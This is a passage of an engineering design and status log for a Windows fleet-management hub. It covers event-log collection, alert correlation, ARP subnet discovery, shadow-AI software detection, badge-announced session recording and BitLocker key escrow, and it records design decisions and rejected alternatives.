**Collection — built and released (hub 1.118.0, agent 3.37.0).** `events.py` (subscriptions,
the versioned document agents receive, ingest, roll-up, caps, retention, counters) /
`events_web.py`, an Events page in the console, and on the agent `Events/WindowsEventReader.cs`
(the query), `Events/EventLogReporter.cs` (the payload) and `Events/EventSubscriptionStore.cs`
(the document it holds). A subscription is a channel plus optional event ids, levels and a
provider substring; the agent compiles all of a channel's subscriptions into **one XPath** and
lets the Windows event service do the filtering, which is the difference between a query and
reading every record on the machine every minute.

**Both open parameters are resolved.**

- **The heartbeat, not a dedicated channel.** It is already bearer-authenticated, already
  per-machine and already polled; a second channel would need its own auth and its own
  offline behaviour to answer the same question. What bounds the volume is not the transport
  but the filter, the per-report cap and the roll-up. The subscription document travels back
  on the same reply, versioned exactly like `config` and `device_policy` — and an **empty
  document is still sent**, because deleting the last subscription has to be able to stop
  collection rather than read as silence.
- **A rule is written against a counter, not against an event** — and the counter is
  `events.summary`, which ships here as the console's own summary rather than being invented
  later by #17. The alternative, a rule condition matching a single record as it arrives, was
  rejected twice over: it would make the rules engine evaluate per ingested row on a path that
  runs on every heartbeat from every PC, and the questions anybody actually asks of an event
  log are counts over a window ("more than ten 4625s on one machine in an hour"), not "this
  record happened".

### Two decisions that cost information, recorded because they did

- **Repeats are rolled up, not stored.** Within `ROLLUP_WINDOW_SECONDS` (five minutes), an
  identical record increments a `count` instead of inserting a row; what is lost is the
  individual arrival times of repeats, and what is kept is the occurrence, the count and the
  span. The rejected alternative — store every record, aggregate at read time — is strictly
  more faithful and was turned down on arithmetic: one account being sprayed writes a 4625
  every few hundred milliseconds, so one machine having a bad afternoon puts six figures of
  rows into the file that is also serving the live charts, to produce a page whose only useful
  content is a number. The identity includes the **message**, so two 4625s naming different
  accounts stay separate rows and the page can still answer "which account".
- **Nothing is back-filled.** A subscription added this afternoon does not walk back through
  last month's Security log. The rejected alternative was an initial catch-up, turned down
  because the first thing it does on a fleet of two hundred PCs is deliver a month of records
  in one burst, at the exact moment somebody is checking whether the feature works.

### The gate, and why it is not a new capability

Reading collected events is **`view` plus machine scope**, like a machine's disks, its BIOS
version or its available updates — the line this hub has now drawn six times. Deciding what
the fleet *collects* is **`manage_settings`**: a subscription is collection configuration in
exactly the sense `metrics.collect_gpu` is, it names no machine and it issues nothing.

Two alternatives were weighed and rejected. `manage_rules`, because a rule is a standing
instruction that acts on a machine and a subscription is not. A new `manage_event_logs`
capability, because it would ship switched off for every existing permission group, and the
first symptom would be a feature that appears to do nothing on a hub that has just installed
it — the same trap `manage_firmware` avoided by shipping live.

### Not done

- **No rule condition over the counters yet.** `events.summary` is the shape one will read;
  growing the rules engine a second condition kind is #17's change, not this one's, and doing
  both in one commit would have made the collection half unreviewable.
- **No per-group targeting.** The subscription set is fleet-wide: one document, one version,
  every agent. Per-`device_groups` targeting is a real want and a real cost (a document and a
  version per machine on a ten-second heartbeat), and nothing yet needs it.
- ~~**No agent release.**~~ **Released** in agent **3.37.0** on 2026-09-22 (`4d10bf3`; re-cut as
  3.37.1 the next day for #20), alongside BitLocker escrow and network discovery. No hub gate
  was needed and none was added: this feature has no per-machine console control to hide, so a
  machine on an older agent simply never reports and `machine_event_state` says "we have not
  been told" rather than "nothing happened". That distinction is the reason that table exists,
  and it is now the thing to read on the Events page while the fleet is mid-upgrade.
- **Never verified against a real event log, and now it can be.** The hub half is tested
  (`tests/test_events.py`). The agent half **compiles** (see the hardware validation note about
  building it from Linux, which is how the two faults that shipped in the first cut were
  found), but `EventLogTests.cs` has never been *run*: the test host needs
  `Microsoft.WindowsDesktop.App`, which exists only on Windows. So the pure parts are written
  down rather than verified.
  **What changed with the release is that the query is now executing on real machines**, which
  it never had before. Until somebody looks at the Events page and sees rows, the honest state
  of this feature is *deployed and unconfirmed* -- and the failure mode it was designed around
  makes that gap invisible, because a fleet that collects nothing looks exactly like a fleet
  with nothing to report. The five checks are in the hardware validation note; the first two
  cost about a minute each.

---

## ✅ 17. Alert correlation and recommended fixes   ·   hub 1.124.0, `event.*` rules variable hub 1.128.0 (drop handling corrected in 1.131.1)   ·   `correlate.py` / `correlate_web.py`

The PRD's "Alert Brain". One machine with high CPU, low memory and a dead service should be
**one** bundle, not three alerts. The substrate was already here — `alerts.py` keeps episodes,
`rules.py` keeps `rule_fires` — so this is grouping over data that exists, plus the two new
inputs from #14 and #16 that make the grouping worth doing.

**Correlation is deterministic before it is anything else**: same machine, overlapping episode
windows, known causal pairs (a full disk, and the service that then failed to write). That is
a rule set and a time window, it is testable, and it never invents a cause. Only the *wording*
on top — a recommended fix, a suggested script — goes to a language model, behind a
**pluggable provider** with no vendor privileged in the schema, off by default, and with the
PRD's own mitigation kept: a suggested script is drafted into the existing script library for
a human to run, never executed from the suggestion. **That provider is #24's**, `ai.complete()`
— one configuration, one audit trail and one off switch for every place a language model is
asked anything, rather than a second one grown here.

Anomaly baselining (FR-02) lands here too, and for the same reason: a per-machine baseline is
a statistic over the history table, not a model.

### Built · hub 1.124.0

`correlate.py` is the model half, `correlate_web.py` the four routes, and the Alerts tab
renders a bundle as a heading over its member cards — a bundle of one is still just an alert
card, because wrapping it in chrome saying "1 alert on PC-04" makes the common case worse than
it was.

* **Grouping.** Same machine, episode windows overlapping within `JOIN_SLACK_SECONDS` (300 s),
  transitively closed with a union-find so three alerts chained through a middle one are one
  bundle rather than two pairs. An ACTIVE episode's window reaches forward to *now*, not to
  its last evaluation, or a week-old ongoing problem could never group with the alert it
  caused this morning.
* **Facets, derived from the rule's condition.** "Is this a disk alert" is answered by "does
  its condition read a `disk.*` variable". That survives an operator renaming the rule or
  writing it in German, which a keyword list over rule names does not.
* **The causal claim.** Six pairs in `CAUSAL_PAIRS`, each a mechanism statable in one
  sentence, and the cause must have STARTED FIRST. Without a match the card says the alerts
  overlap and stops. One claim per bundle, not a list: three competing causes is a bundle the
  operator has to adjudicate, which is the work this was supposed to save.
* **Anomaly baselining.** Median and MAD over a trailing fortnight of `readings`, per machine,
  excluding the last hour so the excursion being judged is not in its own reference set.
  Refuses to answer below 60 samples, and never on a metric whose MAD is zero.
* **The wording layer.** `correlate.recommend()` calls `ai.complete()` with the deterministic
  facts and asks for prose. Every outcome — including the provider being off — lands in
  `ai_requests` under kind `recommend_fix`. The suggested script goes into the script library
  through `scripts.validate_script` **switched off**, so `validate_reference` refuses it at
  rule-save time and `rules.py` refuses it again at fire time.

### Decisions

* **A bundle is a VIEW, not a row** — the open parameter above, settled. There is no
  `alert_bundles` table and no `bundle_id` column. A bundle is a pure function of the open
  alert list the Alerts tab already loads, so it cannot drift from the list it groups.
* **Anomalies do not raise alerts.** They are read by a bundle and by the machine page and
  write nothing. A baseline that alerted would light up the fleet on the morning it shipped,
  from a threshold nobody chose, in a product whose alerting is otherwise entirely
  operator-authored. If a baseline should alert, it belongs in `rules.py` as a variable an
  operator can write a rule against.
* **No new capability.** Reading bundles is `view`; asking for a recommendation is
  `manage_rules` (what ai_web.py already requires of every route that spends a provider call);
  drafting the script is `issue_commands` (what `POST /api/rules/scripts` already requires).
  Machine-named routes take `require_machine`, so scope is checked as well as capability.
* **Scope is applied BEFORE bundling**, not to the finished bundles. Group a scoped
  operator's alerts together with somebody else's and a hostname outside their reach turns up
  in the membership, the causal claim and the recommendation written about it.
* **A model-authored script body containing `{{` is dropped, not escaped.** Templating binds
  a value at run time that nobody reviewed at read time, which reverses the entire safety
  argument. The explanation, which was the useful part, is kept.
* **A recommendation goes stale when its bundle's membership changes.** The row stays, keyed
  on the bundle, carrying the exact alert ids it was written about; a bundle that has since
  gained an alert shows nothing rather than prose about something else.

### Rejected alternatives

* **A stored bundle row with a `bundle_id` on `alerts`.** Rejected on mechanism, not taste.
  Alerts are written from three unrelated code paths, so an id stamped at raise time is a
  grouping computed before the rest of the bundle existed — the second alert of a causal pair
  would never join the first one's bundle. The alternative is invalidating stored bundles on
  every episode refresh, fleet-wide, on every rules tick.
* **Matching facets on the rule's NAME or its alert text.** Works on the rules whoever wrote
  the keyword list imagined, fails silently on the rest, and no test can tell the difference.
* **Mean and standard deviation for the baseline.** Both are dragged by exactly the excursion
  they are meant to detect, and the standard deviation harder because it squares the distance.
* **`cpu → thermal` and `network → liveness` as causal pairs.** The first has an arrow
  pointing both ways (heat throttles, throttling raises load); the second is usually the same
  observation twice rather than a cause. A table that claims a direction it cannot establish
  is the invented cause this feature exists to avoid.
* **A second AI provider or an "ai" capability.** Both rejected upstream, in #24 and #8
  respectively, and nothing here is a reason to revisit either.

### Not done

* **The `event.*` rules variable landed in hub 1.128.0**, closing the last of #16's hand-off:
  `event.count`, `event.critical_count`, `event.error_count`, `event.warning_count` and a
  per-id `event.id_4625.count`, all over the `events.summary_window_seconds` window the
  console's own summary uses. `facet_for_variable` already routes the `event.` family, so an
  event-driven alert bundles with a metric one. Three decisions worth keeping:
  * **A machine with no `machine_event_state` row is UNKNOWN, not zero.** That row is absent
    on an agent too old to know what a subscription is, and zero there would make
    `event.error_count == 0` true across every un-upgraded PC in the fleet — a rule written to
    find the healthy machines would return the ones nobody can see.
  * **An id no subscription asks for is absent, not zero.** The hub never told any agent to
    collect it, so it has no basis for saying the event did not happen.
  * **The per-id family is matched structurally, like `disk.<letter>.*`**, rather than
    validated against the live subscription set. Validating would mean deleting a subscription
    silently makes every rule mentioning it unsaveable, so an operator editing an unrelated
    clause on an old rule would be stopped by a message about a variable they never touched.
  * **A report the per-report cap truncated is UNKNOWN** -- corrected in hub 1.131.1, after
    1.128.0 shipped with the opposite behaviour. `MAX_EVENTS_PER_REPORT` takes the
    TAIL of an oversized report, so two hundred Information events followed by one Critical
    arrive as two hundred Information events with no error attached, and
    `event.critical_count == 0` reads as a measurement. The first version of this change
    ignored drops on the written argument that a machine dropping records has *more* events
    than it could carry and so never reads zero -- true of `event.count`, false of every
    per-level and per-id counter. Review caught it. The state row now carries `dropped_last`
    beside the cumulative `dropped`, because a lifetime counter cannot say whether the number
    in front of you is complete, only that something was lost at some point; distrusting a
    machine forever after one bad afternoon is the failure in the other direction. Sorting a
    report by level before truncating was rejected: it makes the kept slice depend on a
    severity judgement the hub is not the one making, and the roll-up needs arrival order to
    group a run correctly.
  **Both closed in hub 1.141.0 + agent 3.42.0 (2026-10-08)**, as the owner agreed, alongside an
  agent release. The adopted-document residue turned out to need the agent half after all: the
  agent already sent the version it HOLDS on every heartbeat, but the events in that heartbeat
  may have been scanned under the previous document -- a new one can land between scan and send
  -- so the heartbeat's version cannot vouch for its events. Each events report now names the
  document it was filtered with (`version`, read with its subscriptions under one lock); the hub
  stores it as `collected_version` and keeps `event_document_versions` (which ids each document
  version named, written only when a subscription changes), so a per-id count is trusted exactly
  when the report's own document asked for that id. An older agent keeps the timestamp test.
  `last_error_at` survives clean reports, and `event.*` stays UNKNOWN while the counting window
  still contains it. *Rejected:* trusting the heartbeat's `event_subscriptions_version` (the race
  above); comparing `adopted_at` timestamps (a scan reports a minute after adoption, so a later
  timestamp does not prove the document named the id); a counter per subscription instead of
  content hashes (it would churn the fleet on an edit that was reverted). The original
  description of both, kept for the record: The migration itself is no longer the obstacle this entry once
  claimed -- `init_events_db` now does the `PRAGMA table_info` / ALTER-if-missing dance that
  `backups.py` has always done, so the next column is genuinely a one-liner. What is left is
  scope: neither can make a rule fire wrongly, only keep one trusted for a few seconds longer
  than it should be, and both are better done with the agent-side half in hand:
  * **The adopted-document residue.** A per-id count is withheld until the machine reports
    again, but the heartbeat that first carries a new subscription is itself a report, so
    there is one heartbeat -- about ten seconds -- in which the count is trusted and the
    machine has not looked. Storing the agent's adopted document version per machine would
    close it exactly.
  * **The blind interval after an error clears.** One clean report restores trust in the whole
    counting window, including the part of it the machine spent unable to read the channel.
    A `last_error_at` column would let the counters stay UNKNOWN until the window has moved
    past the blind stretch.

  Rejected: a variable per *subscription*, keyed by a slug of the operator's name for it (two
  subscriptions can slug to one name, and renaming one would break every rule referencing it);
  and ids discovered from collected rows rather than from subscriptions (the variable would not
  exist on the quiet morning somebody sits down to write the rule, and would appear only once
  the brute-force was already under way).
* **A recommendation is never asked for on a timer**, only from an operator pressing the
  button on one bundle. A feature that quietly bills a provider per alert episode is one an
  operator discovers from an invoice.
* **No hardware validation.** Everything above is hub-side and was exercised against the test
  suite on Linux; nothing was run against the deployed Windows hub or a real fleet.

**Open parameter still open.** How much reduction is worth claiming (the PRD's 75% is a
marketing number, not a target) — the hub does not report a reduction figure anywhere, and
will not until somebody has a month of real bundles to count.

---

## 🚧 18. Network discovery and shadow IT   ·   sweep + classification hub 1.125.0 · agent 3.37.0

The half of FR-01 that #4 does not cover: an IP-range sweep from an agent already on that
subnet — the same peer-relay trick #10 uses for Wake-on-LAN, since the hub is usually not on
the network it is being asked about — plus an Intune/Azure device cross-reference, and a flag
for anything on the wire that no hub knows about.

Lower priority than it looks. On a fleet where enrollment is driven by MDM the answer is
usually "nothing", and a discovery sweep is a scanner pointed at a colleague's network. That
sentence is why the first slice is shaped the way it is rather than why it was deferred
again: everything below narrows the feature until it cannot be pointed anywhere.

**Built: the sweep and the classification.** `discovery.py` (model, Flask-free) +
`discovery_web.py` (console and agent API), a `discovery_scans` / `discovery_hosts` schema,
a Discovery card on the machine page's Network tab, one `discovery.*` setting, and one new
command type — `network_sweep`, issued to a machine that is already on the subnet. Agent
half: `Network/NetworkSweepExecutor.cs` and `FleetClient.ReportSweepAsync`. **The agent half
shipped in agent 3.37.0** on 2026-09-22; the hub went first, as always, so the sweep starts
working on each machine as that release propagates.

**Both open parameters resolved, and both resolved narrowly:**

- **Discovery is ON DEMAND, and there is no schedule.** A subnet list plus a timer is exactly
  what would turn this into the thing the paragraph above is uneasy about — a scanner
  running against a network on its own, aimed at a range somebody typed once. A sweep has a
  named operator, a `LEVEL_NOTICE` audit row and one target chosen from the machine's own
  adapters. The scheduled version is worth revisiting only once somebody has wanted the
  manual one twice.
- **A discovered device is allowed to become NOTHING.** No enrollment, no naming, no
  grouping, no alert, no command. It is a row and a count. The reason is not caution for its
  own sake: the classification is a MAC match, and a MAC is a claim a device makes about
  itself, so an automatic action on one lets anything on the segment decide what the fleet
  does about it.

**Three decisions worth carrying forward:**

- **ARP, not ping, and the choice is the feature.** A Windows PC at default firewall settings
  does not answer ICMP from an unknown host, so a ping sweep of an office subnet finds the
  printers and misses the PCs — the exact inverse of what a shadow-IT hunt is for. A host
  cannot decline to answer ARP and stay reachable on the segment, so ARP is the one probe
  whose silence really means nothing is there. `SendARP` also needs no raw socket, which
  keeps a packet crafter out of the agent.
- **A sweep can only look at a subnet the relay is itself on, and that bound is doing two
  jobs.** ARP does not cross a router, so it is first a statement of fact. But it is also why
  this cannot be aimed: the target is not a range an operator types, it is one of the subnets
  the chosen machine has already reported living on, and `request_scan` refuses anything
  else. The console offers a picker rather than a text field for the same reason.
- **Classification is computed at READ time, against `machine_nics` as it stands now.** A
  machine enrolled an hour after a sweep turns that scan's "unknown device" into itself,
  because it IS itself; a machine deleted from the fleet turns back into a finding. Storing
  the verdict at ingest would freeze the fleet as it was when the packets went out, and one
  stale false alarm is what teaches a helpdesk to stop reading a shadow-IT list.

**Deliberately NOT in this slice**, each with the reason rather than as a to-do list:

- **The Intune/Azure cross-reference.** **Declined by the owner on 2026-10-08: not to be
  built.** The cost (a Graph app registration, a stored secret, token refresh, a matching
  rule) buys the least on an MDM-driven fleet. Reopen only if enrollment stops being the
  source of truth. The original reasoning stands below. It needs a Graph credential in the hub's secret
  store, a token refresh path and a device-matching rule of its own — a feature the size of
  #4, not a column on this card. It is also the half with the least to say on a fleet whose
  enrollment is already MDM-driven: a device in Intune and not in the hub is a hub gap, which
  is #4's subject.
- **A fleet-wide sweep verb.** #10 has one, so its absence here needs saying: a wake is one
  UDP frame per target, a sweep is a few hundred ARP probes per subnet, and one click that
  does that across every site at once is the shape of the worry at the top of this entry.
- **MAC vendor (OUI) lookup** -- **built in hub 1.141.0** (owner's choice, 2026-10-08): a
  committed snapshot of the IEEE MA-L/MA-M/MA-S registries in `hub/data/oui.tsv.gz`, rebuilt by
  `tools/refresh_oui.py`, matched longest prefix first, and shown under the MAC. The staleness
  worry below turned out to be the gentle direction for THIS table: the IEEE never reassigns a
  block, so an old snapshot lacks new vendors rather than mislabelling anyone. A device-chosen
  (locally administered) MAC is labelled "Private address" instead of looked up. *Rejected:* a
  live download from the hub (an outbound dependency and a runtime failure path for a
  convenience); MA-L only (thousands of small vendors would read "IEEE Registration Authority").
  The snapshot itself is owed -- see 4e at the top. Original note:
  It would make the unmanaged column far more readable — most
  of it is printers and access points — but it needs a vendor table to carry and keep
  current, and a stale one mislabels rather than fails. Worth doing; worth doing on purpose.
- **An agent-version gate on the card.** Every other version-sensitive surface has a `MIN_*`
  constant in `hub/static/js/`; this one has none, because an agent too old for the executor
  fails the command with `unknown command type: network_sweep`, which the card renders
  verbatim. Telling the operator what is actually wrong beats a button that is absent for
  reasons the console cannot explain — and the constant would have had to name a release
  that has not been cut.

**What is tested, stated precisely, because the two halves are not in the same state.** The
hub half is exercised against literal payloads with no network at all -- `tests/
test_discovery.py` and `tests/test_discovery_web.py`. **The agent half has no tests and has
never been executed**; it was COMPILED (`dotnet build ... -p:EnableWindowsTargeting=true`,
clean), which is worth doing and caught a `Dns.GetHostEntryAsync` overload that does not
exist, but compiling is not running. The agent test host wants `Microsoft.WindowsDesktop.App`,
which has no Linux build, so nothing here has executed a single line of
`NetworkSweepExecutor`.

What neither could cover is `SendARP` against real hardware -- how long an unanswered address
actually blocks for, whether 32 probes in flight is polite on a busy segment, what a VPN or
Hyper-V virtual switch does to the interface Windows picks, and whether reverse DNS on a
Windows domain is fast enough to be worth the ten-second budget. Expect the same shape of
finding #10's `NicReader` produced on first contact.

---

## ✅ 19. Endpoint security odds and ends   ·   **BitLocker key escrow hub 1.131.0** · **shadow-AI detection hub 1.133.0** · **session recording hub 1.142.0 + agent 3.43.0**

Three small things from FR-06 and FR-07 that share no code. All three are built; session
recording's agent half waits on the 3.43.0 release (see *Owed locally*).

- **BitLocker key escrow.** ✅ **Done, hub 1.131.0** — see below. Auto-enable is deliberately
  NOT part of it; see *Rejected alternatives*.
- **Shadow-AI detection.** ✅ **Done, hub 1.133.0**, exactly as scoped: a query over the
  inventories and a policy list, no new channel and no agent change. `software.genai_matches`
  matches the `security.genai_watchlist` setting (name fragments, shipped with a default of
  eleven: ChatGPT, Claude, Copilot, Gemini, Perplexity, DeepSeek, Ollama, LM Studio, GPT4All,
  AnythingLLM, Msty) case-insensitively against the Windows software inventory (#25 B) and
  Android's app labels and packages; `GET /api/software/genai` serves it at `view` + scope, and
  the **Reports** page lists the findings under a sentence saying it blocks nothing.
  Decisions: **removing a name from the watch list is how a tool is sanctioned** -- a second
  "approved" list was turned down as two places to misspell one name; fragments are kept long
  enough not to collide ("jan" for Jan.ai would flag every "Janitor"); matching is done in
  Python rather than SQL LIKE so an operator's `%` or `_` is literal. **It depends on #25 B's
  agent release for Windows findings** -- until that is cut, only Android devices can match.
  Not done: an alert rule over findings (a `software.*` rules variable is the natural next
  step, and should be built the way #16's `event.*` variables were), and browser-based AI use,
  which no installed-software query can see.
- **Remote session recording.** ✅ **Built, hub 1.142.0 + agent 3.43.0** (`recordings.py`,
  `recordings_web.py`, `remote-recorder.js`, `recordings.js`, agent `RecordingBadge.cs`).
  Originally scoped as video and keystroke capture for the audit trail, stored outside the hub
  DB; the decisions below narrowed it to video. The one with real cost, and the one with a real
  question attached: recording a colleague's screen is a decision to take deliberately, not a
  default to leave on.
  **Decision (owner, 2026-10-08): never silent.** The agent shows a small "Recording Screen"
  badge, topmost, top-left, for the whole recording, and it also shows on the lock screen and
  with nobody signed in. A LocalSystem service cannot draw on a desktop from session 0, so the
  badge is a helper the service launches into the active console session (`CreateProcessAsUser`
  with a SYSTEM token, on `winsta0\Winlogon` while the secure desktop is up). The recording
  stops if the helper dies, and the audit log records who recorded which PC and for how long.
  *Rejected:* a badge only inside a signed-in user's session (the lock screen is exactly when
  nobody would see it), and a recording with no badge (the policy question above).
  **Decisions (owner, 2026-10-08), now built as decided:**
  * **Video only.** No keystroke capture. *Rejected:* keystrokes (a recording of everything
  typed is a password log by another name).
  * **Who may record:** whoever may remote-view that PC, i.e. the remote-view capability *and*
  scope (`access.require_machine()`), not a separate recording capability.
  * **A reason is required** at start and is written to the audit log with who, which PC and
  for how long.
  * **Stored on the hub, per user:** each recording belongs to the operator who made it. It can
  be **shared** with other hub users and **downloaded**; both are audited. **Retention: kept
  until deleted**, no expiry. *Rejected:* a default 30-day expiry (the owner wants them kept).
  Consequence to plan for: disk grows without bound, so the console should show total
  recording size per user and let the owner delete.
  * **Sharing** is by permission group, by named individual, or a mix of both on one
  recording.
  * **Extending needs no reason**; the one given at start covers the recording.
  * **10 minute maximum.** The browser shows a **60 second countdown** before the end and asks
  to extend; with no answer the recording ends. The countdown is browser-side only, so it is
  never in the recorded video. *Rejected:* an unlimited recording (one left running by
  accident fills the hub's disk and is a privacy problem in itself).
  * **Decided 2026-10-09 (owner):** recordings live in the hub install directory,
  `<install>\data\<owner email>\recordings\<id>.webm` (`app.RECORDINGS_ROOT`,
  overridable with `HUB_RECORDINGS_DIR`); a group share **follows the group's membership** as it
  changes (checked against the viewer's groups on every request, like a device group in rules);
  **no re-sharing** -- only the owner shares or deletes.
  **How it was built, and what was rejected:**
  * **The browser records, not the agent.** A MediaRecorder on the viewer's own stream (the
    WebRTC MediaStream, or the hub relay's canvas) uploads webm chunks in order, as `PUT`s so
    the CSRF token still applies without joining `CSRF_UPLOAD_ENDPOINTS`. *Rejected:* recording
    on the agent, which is a second encoder on a PC already encoding the stream and a second
    upload path for a picture the console already holds.
  * **The badge gates the video.** Start puts a `record` signal on the session's existing
    signaling channel; the helper raises the badge and answers `recording` with what it did.
    The hub stores nothing until that answer is `shown`. An agent older than 3.43.0 never
    answers, so its recording fails after about 25 s instead of running unannounced -- the
    hub gates on the answer, not on a `MIN_*` version constant.
  * **One window per desktop.** A thread that owns a window can never move desktops, so each
    desktop the session reaches (Default, Winlogon) gets its own badge window on its own
    thread. A desktop it cannot be put on is reported, and the hub ends the recording.
  * **It ends with the helper.** A new helper's offer means the old badge is gone, so it ends
    every live recording of the session (`helper_restarted`). Session end, the TTL sweep, the
    deadline and an unconfirmed badge each end one too (`recordings.reconcile`).
  * **One stream per recording.** A switch to the hub relay ends the recording
    (`stream_changed`) rather than splicing a second webm header into the file.
  * **...and a session switch continues it as the next part** (hub 1.149.0). Switching user,
    signing in or signing out relaunches the helper, so the two rules above ended every
    recording at the first switch. After `helper_restarted` or `stream_changed` the browser
    now waits for the new picture and starts a continuation: same series, part + 1, the
    first part's reason (no dialog), its shares copied, and its own badge confirmation, so
    the new session shows "Recording Screen" before anything of it is stored. The series
    keeps its deadline (a switch in the last minute leaves up to a minute, capped at one minute
    past the agreed time for the whole series -- review of #131), or switching user would reset the ten-minute
    limit; continuing is accepted only for the same operator and session, within 2 minutes,
    up to 20 parts. Sharing any part shares the series, and the Recordings page labels each
    row "Part N". An operator's Stop never continues. *Rejected:* one continuous file across
    the switch -- it needs the browser to record a canvas it redraws every frame and the hub
    to pause rather than end while the new badge comes up, which costs CPU in every
    operator's browser and a third live state, to save one file per switch.
  * **Locked like `.env`.** `envfile.protect_directory` restricts the `data` folder to SYSTEM,
    Administrators and the hub's own account at every start, with inheritable entries so each
    new recording is born private. *Rejected:* a BLOB column -- every database backup would
    copy every recording.
  * **Gates.** Making one: `remote_control` + scope, and only the operator who opened the
    session. Watching one: owner or share, nothing else -- a shared recording is watchable by
    someone who cannot remote into that PC, which is the point of sharing it. Unknown, not
    yours and not shared all answer 404. The assistant is denied every recording route: the
    video is bytes of somebody's screen, and the list's reasons routinely name people.
  * **Not done:** a superuser or admin override to see or delete other people's recordings
    (the owner said recordings belong to their owner; an operator who leaves keeps their
    recordings until someone with disk access removes them); seeking in long recordings is
    limited, because a MediaRecorder webm carries no cue index.
  * **Watching is audited too**, which goes one step past the decision (downloads audited).
    Review found the video route serves the same bytes with or without `?download=1`, so
    auditing only the Download button audited the button, not the copy. Every access now
    writes `recording_view`, once per viewer per recording per 30 minutes so a player's
    range requests are one row; `?download=1` still writes `recording_download` every time.
  * **Later, with agent 3.43.0:** a `MIN_RECORDING_AGENT` constant would hide **Record** for
    older agents instead of letting them fail after the badge timeout (review suggestion).

### BitLocker key escrow · hub 1.131.0 · `bitlocker.py` / `bitlocker_web.py`

*Version history worth keeping: PR #74 merged carrying 1.121.0 while `main` had already
moved to 1.125.1, so git took main's higher value and the feature landed with **no bump of
its own**. It reaches a deployed hub only because a later PR bumped past it. This is the
third time a parallel branch has lost a version this way -- a clean merge proves nothing
about `HUB_VERSION`, because both sides edited the same line.*

**The failure this closes is the one that costs a machine.** BitLocker locks a volume on its
own — a firmware update that moves the TPM measurement, a disk moved into another chassis, a
user who fails the PIN often enough — and at that point the 48-digit recovery password is the
only way back in. Before this the hub could see that a PC existed and could not say whether
anybody held its key, so the honest answer to "we are locked out of OTTOWIENS" was to reimage
it. A key nobody escrowed is discovered missing exactly once, at the worst moment, by somebody
who cannot do anything about it.

**Posture is stored in the database; recovery passwords never are.** The passwords go into the
`.env`-master-key-wrapped sidecar `backups.py` already gives the BIOS setup password, keyed by
machine name so a blob copied between machines fails to decrypt rather than being handed to the
wrong PC. `fleet.db` keeps only the protector *ids* — a GUID is an index, not a secret. That
split is what makes the rest cheap: deciding what the hub is missing is plain SQL on the
heartbeat path, the secret store opens only when a key arrives or an operator asks, and no
recovery password is ever inside the file `backup.hub_enabled` copies to a bucket.

**Keys do not ride the heartbeat.** The heartbeat carries posture; the hub answers with
`bitlocker_escrow_wanted`, the ids it has no row for; the agent then POSTs exactly those to
`/api/agent/bitlocker/keys`. Three properties fall out and each was the point: a settled fleet
transmits no key material at all, a protector rotated on a machine is picked up within one
heartbeat with nothing scheduled, and the hub asks for what it lacks rather than being handed
everything every time. The server recomputes the wanted set when the keys arrive, so an
enrolled agent cannot file ids it invented.

**Reading a key is an event, not a lookup.** `POST /api/bitlocker/<machine>/reveal` behind the
new `read_recovery_keys` capability plus machine scope, one protector per call, named in the
body rather than the path (a URL is kept by browser history, proxies and screenshots), audited
at security level *before* the key is produced. That audit row is the whole argument for a hub
holding these keys at all.

**A key is never deleted because a machine stopped reporting its protector.** A decrypted disk
or a half-failed inventory leaves the escrowed password exactly where it was; the orphan is
shown on the card instead of pruned. Pruning on report would make one bad inventory the thing
that erases the only copy of a key — the failure this feature exists to prevent, arriving by a
new route. The one place that destroys a key is deleting the machine, which already means "this
PC is gone".

### Decisions

- **Its own capability, not `manage_backups`.** The store is an implementation detail the two
  happen to share. Folding them together would have granted the fleet's recovery passwords
  silently, on the day it shipped, to everyone who could configure a backup destination.
- **Reading the posture is `view`.** Whether a laptop is encrypted is inventory in the sense
  its model and its disks are. Holding the key is the privilege; knowing the lock exists is not.
- **`security.escrow_bitlocker_keys` defaults ON**, which is the opposite of how the backup
  toggles default, and the difference is which way each fails. A backup that runs unasked
  writes somebody's files to a bucket they did not choose; escrow that does not run costs a
  machine. It is already gated by a deliberate act — no `BACKUP_MASTER_KEY`, no collection.
  Turning it off stops collection and never deletes what is escrowed.
- **No agent version gate on the card**, unlike the Files and Processes tabs. Nothing on it
  asks a machine to do anything, so `support: null` — "no agent has told us" — already says
  what a `MIN_*_AGENT` constant would, and says it correctly for a machine that is merely
  offline.
- **Protector kinds are flattened to two on the wire**, `recovery_password` or `other`, rather
  than Microsoft's eleven-value enum. The only decision the hub makes with the answer is
  whether there is a transferable secret to ask for; shipping the full enum invites the hub to
  grow opinions about TPM-and-PIN that belong on the machine, which is #9's argument for
  keeping vendor dispatch off the hub.
- **A machine merge is refused when the escrowed keys either side holds cannot be moved.** A merge
  moves posture, escrow index and secret blob together, and the blob is the one of the three with
  no retry: by the time it moves, the dropped hostname has no `machine_info` row, so
  `/api/machines/merge` answers 404 for it and "restore the master key and merge again" is not
  something an operator can do. So the question is asked before the first `DELETE`
  (`bitlocker_web.escrow_blocked`), the merge does not happen, the duplicate stays on the board
  where somebody can see it, and the refusal is audited at security level. A machine with nothing
  escrowed is never blocked -- most of the fleet, and all of it on a hub with no master key.
  **Both blobs are read, not just the dropped one.** The move unions the two key sets, so an
  unopenable survivor blob fails it just as hard, and that is the likelier hub: the long-lived
  machine escrowed before a master key rotation, the duplicate after it. A source-only check
  cleared that merge and stranded the keys anyway, which is the whole failure again with the
  operands swapped.

### Rejected alternatives

- **Auto-enabling BitLocker across the fleet**, which the original bullet above named. Turning
  encryption *on* is a different risk class from storing the key: it is a long conversion on a
  machine somebody is using, it can want a TPM that is not initialised, and on a misconfigured
  volume it is how a fleet locks itself out — which is the exact outcome this feature exists to
  make survivable. Escrow first, so that when auto-enable is built there is already somewhere
  for its keys to go. Still open.
- **Escrowing to Active Directory instead.** `BackupRecoveryInformationToActiveDirectory` is
  right there on the WMI class and is the answer for a fleet with a healthy DC. It was not
  chosen because #4's entry records that this deployment's directory integration has never run
  against a real DC, and because a hub that cannot read the key it tells you exists is not
  escrow. The two are not exclusive — a later change can call it as well.
- **Storing the passwords in `fleet.db` beside the posture.** One table, no sidecar, no master
  key. Rejected: that file is what `backup.hub_enabled` ships offsite, so every recovery
  password in the fleet would land in a bucket with it.
- **Pruning escrowed keys the machine no longer reports.** Tidier, and the one form of
  tidiness that can destroy the thing the feature is for.
- **A fleet-wide encryption posture view.** That is #25 phase D's, which this board already
  splits the same way: #25 *reports* a posture, #19 *acts* on one. Building it here would have
  been two answers to one question in two places.
- **Letting a merge finish and leaving the keys behind**, which is what it did through hub 1.131.0:
  it reported success, deleted the dropped identity row, and left the recovery passwords filed
  under a hostname the console no longer shows. They were still readable by name through the API,
